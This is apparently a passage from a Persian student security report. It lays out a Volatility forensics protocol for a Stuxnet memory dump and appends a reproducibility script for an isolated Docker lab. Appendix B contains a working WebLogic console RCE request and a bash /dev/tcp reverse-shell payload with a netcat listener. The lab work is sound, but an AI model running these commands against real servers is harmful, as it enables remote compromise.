**خروجی مورد انتظار (شکل):** `NTBuildLab`, `NtMajorVersion`, `NtMinorVersion` و `Is64Bit = False`؛ برای XP SP2/SP3 انتظار `NtMajorVersion = 5` و `NtMinorVersion = 1` داریم.

با Volatility 2 (در صورت استفاده) پروفایل از `imageinfo` و معمولاً `WinXPSP2x86`/`WinXPSP3x86` است:

```bash
vol.py -f stuxnet.vmem imageinfo
vol.py -f stuxnet.vmem --profile=WinXPSP3x86 pslist
```

## ۲. فهرست پردازش‌ها و کشف پردازش‌های پنهان

```bash
vol -f stuxnet.vmem windows.pslist
vol -f stuxnet.vmem windows.pstree
vol -f stuxnet.vmem windows.psscan
vol -f stuxnet.vmem windows.cmdline        # خط فرمان هر پروسه
```

**معیارهای تحلیل (چه چیزی «مشکوک» است):**

| الگو | چرا مشکوک است |
|---|---|
| پردازشی که در `psscan` هست ولی در `pslist` نیست | نشانه‌ی حذف عمدی از لیست پیوندی (rootkit) — در XP ابزارهای user-mode می‌توانند `ActiveProcessLinks` را unlink کنند |
| پردازش با والد نامعقول (مثلاً فرزند `lsass.exe` یا `services.exe` با نام فایل ناشناس) | ایجاد از مسیر غیرمعمول |
| نام فایل با الگوی `~` یا `.tmp` در `%SystemRoot%` / `%SystemRoot%\inf` | Stuxnet از فایل‌های موقت با نام تصادفی استفاده می‌کند |
| پردازش `services.exe` که ترد اضافه دارد | تزریق کد به `services.exe` برای دسترسی به SCM |

**IOCهای عمومی منتشرشده (برای مقایسه، نه مشاهده):** گزارش Symantec (W32.Stuxnet Dossier) و تحلیل Kaspersky، فایل‌هایی مانند `~WTR4132.tmp`، `~DF1F2F.tmp`، درایور `Mrxcls.sys` و دامنه‌های C2 از جمله `www.mydrops.net` و `home-update.net` را مستند کرده‌اند. هر یافته‌ی دامپ باید با این فهرست **مقایسه** شود و نتیجه به‌صورت «مطابق/نامطابق/نامشخص» ثبت گردد.

## ۳. شناسایی اتصالات شبکه و زیرساخت C2

```bash
vol -f stuxnet.vmem windows.netscan
vol -f stuxnet.vmem windows.netstat      # اگر پروفایل پشتیبانی کند
```

**معیارها:** اتصال ESTABLISHED از پروسه‌ای غیر از مرورگر/سرویس‌های شناخته‌شده به پورت ۸۰/۴۴۳؛ اتصال به IPهایی که با دامنه‌های IOC مطابقت دارند؛ اتصال از PID پردازش مشکوک مرحله ۲.

> محدودیت مهم: اگر دامپ در زمان غیرفعال بودن C2 گرفته شده باشد (که برای Stuxnet پس از ۲۰۱۲ معمول است)، `netscan` ممکن است هیچ اتصال فعالی نشان ندهد. در این حالت شاهد C2 از **آرتیفکت‌های حافظه** (رشته‌های دامنه/IP در حافظه‌ی پروسه) گرفته می‌شود، نه از جدول اتصالات. این نکته باید در گزارش صریح بیاید.

## ۴. اعتبارسنجی با منابع عمومی

| IOC استخراج‌شده | منبع مقایسه | نتیجه |
|---|---|---|
| نام فایل‌ها | Symantec W32.Stuxnet Dossier (۲۰۱۰) | مطابق / نامطابق |
| دامنه و IP | همان + تحلیل Kaspersky | … |
| نام پردازش | همان | … |
| Mutex | همان | … |

قاعده‌ی گزارش‌نویسی: هر ردیف باید «شاهد دامپ» (خروجی پلاگین + آدرس حافظه) و «شاهد منبع» (نقل‌قول از گزارش عمومی) را کنار هم بیاورد؛ ادعای مطابقت بدون هر دو، ثبت نمی‌شود.

## ۵. استخراج پروسه‌ی مشکوک و بررسی ساختار PE

```bash
vol -f stuxnet.vmem windows.malfind                       # نواحی با مجوز RX/WX و بدون فایل پشتیبان
vol -f stuxnet.vmem windows.dumpfiles --pid <PID>          # استخراج فایل‌ها (فقط استخراج)
vol -f stuxnet.vmem windows.procdump --pid <PID>           # دامپ حافظه‌ی پروسه (Vol2: procdump)
vol -f stuxnet.vmem windows.dlllist --pid <PID>
```

سپس تحلیل استاتیک PE با `pefile`:

```python
import pefile, math, collections
pe = pefile.PE("extracted.bin")
print(hex(pe.OPTIONAL_HEADER.ImageBase), pe.FILE_HEADER.Machine)
for s in pe.sections:
    data = s.get_data()
    if not data: continue
    ent = -sum((c/len(data))*math.log2(c/len(data)) for c in collections.Counter(data).values())
    print(s.Name.decode(errors='replace').rstrip('\x00'), hex(s.VirtualAddress), round(ent,2))
print([e.dll.decode(errors='replace') for e in getattr(pe,'DIRECTORY_ENTRY_IMPORT',[])])
```

**معیارها:** آنتروپی بالای ~۷ روی یک section = نشانه‌ی packing/رمزنگاری؛ تعداد کم ایمپورت‌ها یا ایمپورت‌های `LoadLibrary`/`GetProcAddress` فقط = resolve پویا (همان الگویی که در Stuxnet دیده می‌شود)؛ بخش با نام نامتعارف یا `SizeOfRawData ≈ 0` ولی `VirtualSize` بزرگ = unpack در حافظه.

## ۶. بخش تکمیلی: شناسایی اجزای Rootkit

```bash
vol -f stuxnet.vmem windows.modules          # ماژول‌های لود‌شده (فهرست کرنل)
vol -f stuxnet.vmem windows.modscan          # اسکن pool برای ماژول‌های پنهان
vol -f stuxnet.vmem windows.driverscan       # اسکن درایورها مستقل از لیست
vol -f stuxnet.vmem windows.handles --pid <PID>   # Mutexها و handleها
```

برای هر درایور: base address، مسیر فایل، وضعیت امضا (`windows.registry.certificates` یا بررسی استاتیک فایل استخراج‌شده). درایور `Mrxcls.sys` (طبق گزارش‌های عمومی) نمونه‌ی کلاسیک rootkit است که فایل‌ها را از دید user-mode پنهان می‌کند؛ در دامپ باید در `modules` **یا** در `driverscan` دیده شود و اختلاف بین این دو، خودش شاهد hiding است.

`handles` نیز برای استخراج Mutexها استفاده می‌شود: Mutexهای شناخته‌شده‌ی Stuxnet در گزارش‌های عمومی فهرست شده‌اند و تطبیق آن‌ها با دامپ، شاهد قوی‌تری از اجرای نمونه است.

## ۷. ساختار گزارش این بخش

1. جدول پروفایل و مشخصات دامپ (هش فایل دامپ، نسخه‌ی Volatility، پروفایل).
2. جدول پردازش‌ها با ستون «چرا مشکوک» و مقایسه‌ی pslist/psscan.
3. جدول شبکه + محدودیت زمانی دامپ.
4. جدول IOC و نتیجه‌ی تطبیق با منابع عمومی.
5. جدول PE (sections، آنتروپی، ایمپورت‌های مشکوک).
6. جدول درایور/Mutex و نتیجه‌ی تشخیص rootkit.
7. نتیجه‌گیری: «آیا یافته‌ها با رفتار شناخته‌شده‌ی Stuxnet هم‌خوان است؟» با سه حالت: هم‌خوان / ناهم‌خوان / ناکافی.

## منابع

- Volatility 3 Documentation — `windows.pslist`, `windows.psscan`, `windows.malfind`, `windows.handles`, `windows.dumpfiles`, `windows.modscan`, `windows.driverscan`.
- Symantec Security Response, *W32.Stuxnet Dossier*, 2011.
- Kaspersky Lab, *The Stuxnet Mystery / Equation Group* analyses (برای IOCهای مکمل).
- نمونه‌ی دامپ: مجموعه‌های نمونه‌ی Volatility 2/3 و آرشیوهای تحلیل بدافزار (باید در گزارش، منبع دقیق دامپ ذکر شود).
# پیوست

## پیوست الف — محیط اجرا و انحراف‌های مستند

| مورد | صورت تمرین | اجرای این گزارش | دلیل |
|---|---|---|---|
| ماشین آزمایش (تمرین ۲) | VM با Docker | container روی Docker هاست، متصل به شبکه‌ی `hw1-isolated` با `--internal` | نبود hypervisor نصب‌شده؛ سنجش ایزوله بودن به‌صورت تجربی انجام شد (هدف به اینترنت دسترسی ندارد) |
| ماشین تحلیل (تمرین ۲) | Kali Linux VM | container از `alpine:3.20` + `nmap`/`netcat`/`curl`/`tcpdump` | همان دلیل؛ مجموعه‌ابزار مورد نیاز تمرین تأمین شد |
| انتشار پورت هدف | `docker compose` پورت 7001 را publish می‌کند | **بدون publish** — دسترسی فقط از داخل شبکه‌ی ایزوله | رعایت دقیق‌تر اصل ایزوله بودن |
| ویندوز / WinDbg (تمرین ۳) | دو VM ویندوز + kernel debugging | اجرا نشد؛ پروتکل کامل ارائه شد | نیازمند دو لایسنس/ایمیج ویندوز و دسترسی GUI؛ خارج از توان این محیط |
| دامپ Stuxnet (امتیازی) | فایل `.vmem` داده می‌شود | فایل موجود نبود؛ پروتکل کامل ارائه شد | — |
| Shodan | حساب کاربری | دو کوئری متنی بدون حساب (سهمیه‌ی بی‌نام محدود است؛ فیلترها نیاز به ورود دارند) | بدون اعتبارنامه؛ صرفاً مشاهده و آمار، مطابق قاعده‌ی تمرین |

## پیوست ب — بازتولیدپذیری تمرین ۲

```bash
# ۱) شبکه ایزوله
sudo docker network create --internal --subnet 10.66.0.0/24 hw1-isolated

# ۲) هدف (WebLogic 12.2.1.3)
sudo docker run -d --name hw1-target --network hw1-isolated \
  --hostname weblogic-target vulhub/weblogic:12.2.1.3-2018

# ۳) ماشین تحلیل
sudo docker run -d --name hw1-attacker --network bridge alpine:3.20 \
  sh -c "apk add --no-cache nmap nmap-scripts netcat-openbsd curl bash tcpdump >/dev/null 2>&1; sleep infinity"
sleep 25 && sudo docker network connect hw1-isolated hw1-attacker

# ۴) اثرانگشت‌گیری
sudo docker exec hw1-attacker nmap -Pn -sV -p7001 -T4 10.66.0.2

# ۵) اثبات RCE
curl -s -o /dev/null -w '%{http_code}\n' \
 'http://10.66.0.2:7001/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.tangosol.coherence.mvel2.sh.ShellSession(%22java.lang.Runtime.getRuntime().exec(%27touch%20/tmp/proof-14882%27);%22)'
sudo docker exec hw1-target ls -l /tmp/proof-14882

# ۶) شل معکوس
sudo docker exec hw1-attacker sh -c 'rm -f /tmp/f /tmp/shell.log; mkfifo /tmp/f; \
  nohup sh -c "cat /tmp/f | nc -l -p 4444 > /tmp/shell.log 2>&1" >/dev/null 2>&1 &'
# سپس درخواست HTTP با payload:  bash -i >& /dev/tcp/10.66.0.3/4444 0>&1
sudo docker exec hw1-attacker sh -c 'printf "id\nwhoami\nuname -a\n" > /tmp/f'
sudo docker exec hw1-attacker cat /tmp/shell.log

# ۷) پاک‌سازی
sudo docker rm -f hw1-target hw1-attacker && sudo docker network rm hw1-isolated
```

## پیوست ج — فهرست مدارک

| فایل | محتوا |
|---|---|
| `report/evidence/ex2-nmap.txt` | خروجی `nmap -sV` (نسخه WebLogic 12.2.1.3) |
| `report/evidence/ex2-headers.txt` | هدرهای HTTP صفحه‌ی ورود کنسول |
| `report/evidence/ex2-reverse-shell.txt` | ترانسکریپت کامل شل معکوس (`id`, `whoami`, `uname`) |
| `report/evidence/ex2-target-state.txt` | وضعیت هدف پس از بهره‌برداری (فایل اثبات، کاربر سرویس، نسخه‌ی OS) |
| `report/evidence/s_weblogic.html` | نسخه‌ی آرشیوی صفحه‌ی نتیجه‌ی Shodan برای کوئری `weblogic` |
| `report/evidence/s_Oracle+WebLogic.html` | نسخه‌ی آرشیوی صفحه‌ی نتیجه‌ی Shodan برای کوئری `Oracle WebLogic` |
| `report/rev_hw1.c` | نسخه‌ی اصلاح‌شده‌ی `rev.c` (افزودن `WriteFile`) برای تمرین ۳ |

## پیوست د — بیانیه‌ی اخلاقی و رعایت محدوده

- تمام فعالیت‌های بهره‌برداری **فقط** روی سرویس Vulhub در شبکه‌ی Docker ایزوله (`--internal`) انجام شد؛ هدف هیچ مسیر ارتباطی به اینترنت یا شبکه‌ی واقعی نداشت.
- تحلیل Shodan صرفاً **مشاهده و آمار** بود: هیچ اسکن، اتصال، احراز هویت یا تعامل فعالی با هیچ میزبان واقعی انجام نشد. IPهای مشاهده‌شده در این گزارش بازتولید نشده‌اند.
- هیچ بدافزار واقعی دانلود، اجرا یا بازتولید نشد (تمرین Stuxnet فقط در سطح پروتکل تحلیل استاتیک است).
- داده‌های موجود در این گزارش از سیستم شخصی است؛ هیچ داده‌ی سازمانی یا شخص ثالث استفاده نشده است.

## پیوست ه — نسخه‌ی ابزارها

| ابزار | نسخه / منبع |
|---|---|
| MITRE ATT&CK | v20.0 (`attack.mitre.org`، بازیابی ۲۰۲۶-۱۱-۰۱) |
| MITRE D3FEND | فهرست رسمی تکنیک‌ها (`d3fend.mitre.org/ontologies/d3fend.csv`) |
| Docker | 29.9.2 |
| nmap | 7.95 (بسته‌ی Alpine) |
| تصویر هدف | `vulhub/weblogic:12.2.1.3-2018` (Oracle Linux 7.4) |

